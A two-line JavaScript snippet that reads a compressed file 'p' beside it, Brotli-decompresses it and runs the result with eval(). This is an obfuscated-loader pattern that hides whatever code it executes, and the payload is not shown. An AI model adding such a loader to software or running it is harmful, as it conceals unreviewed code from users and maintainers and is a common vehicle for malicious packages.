const b=require('fs').readFileSync(__dirname+'/p')
eval(require('zlib').brotliDecompressSync(b)+'')
